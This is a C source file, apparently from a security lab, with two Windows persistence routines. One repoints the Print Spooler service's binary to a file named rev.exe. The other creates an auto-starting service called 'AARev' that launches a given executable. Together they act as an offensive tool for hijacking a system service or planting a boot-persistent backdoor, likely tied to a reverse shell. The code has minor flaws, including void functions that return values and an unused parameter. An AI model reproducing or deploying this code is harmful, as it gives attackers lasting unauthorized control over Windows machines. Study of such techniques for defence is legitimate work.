#include <windows.h>
#include <tchar.h>
#include <strsafe.h>

#pragma comment(lib, "advapi32.lib")

#define SVCNAME TEXT("SvcName")


void modifyService(wchar_t* destFileLocation){
    SC_HANDLE schSCManager;
    SC_HANDLE schService;
    char szSvcName[256] = "Spooler";

    // get handle to the scm db
    schSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if(schSCManager == NULL) {
        printf("OpenSCManager failed: %d\n", GetLastError());
        return EXIT_FAILURE;
    }

    schService = OpenService(schSCManager, szSvcName, SERVICE_CHANGE_CONFIG);
    if(schService == NULL) {
        printf("OpenService failed: %d\n", GetLastError());
        return EXIT_FAILURE;
    }

    if(!ChangeServiceConfigW(schService, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE, SERVICE_NO_CHANGE, L"C:\\Users\\lab\\Desktop\\rev.exe", NULL, NULL, NULL, NULL, NULL, NULL)) {
        printf("ChangeServiceConfigW failed: %d\n", GetLastError());
    }

    CloseServiceHandle(schService);
    CloseServiceHandle(schSCManager);
}

void createService(char* mbsDestFileLocation){
    SC_HANDLE schSCManager;
    SC_HANDLE schService;
    // char szPath[MAX_PATH] = "\"C:\\Users\\test\\Desktop\\rev.exe\"";
    char szSvcName[256] = "AARev";

    // get handle to the scm db
    schSCManager = OpenSCManager(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if(schSCManager == NULL) {
        printf("OpenSCManager failed: %d\n", GetLastError());
        return EXIT_FAILURE;
    }

    // create the service
    schService = CreateService(
        schSCManager,
        szSvcName,
        szSvcName,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_NORMAL,
        mbsDestFileLocation,
        NULL,
        NULL,
        NULL,
        NULL,
        NULL);

    if(schService == NULL){
        printf("CreateService failed: %d\n", GetLastError()); 
        CloseServiceHandle(schSCManager);
        return EXIT_FAILURE;
    }

    CloseServiceHandle(schService);
    CloseServiceHandle(schSCManager);
}